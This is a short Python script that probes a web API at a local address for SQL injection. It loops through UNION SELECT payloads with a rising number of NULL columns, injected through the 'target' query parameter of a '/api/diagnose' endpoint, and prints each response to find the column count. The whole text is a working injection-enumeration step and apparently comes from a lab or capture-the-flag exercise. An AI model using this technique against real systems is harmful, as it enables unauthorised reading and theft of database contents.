import urllib.request
import urllib.parse

for i in range(1, 15):
    cols = ','.join(['NULL'] * i)
    url = f"http://127.0.0.1:26786/api/diagnose?target=localhost' UNION SELECT {cols}--"
    try:
        req = urllib.request.Request(url)
        resp = urllib.request.urlopen(req, timeout=5)
        body = resp.read().decode()
        print(f"Columns {i}: {body[:100]}")
    except Exception as e:
        print(f"Columns {i}: ERROR - {str(e)[:80]}")

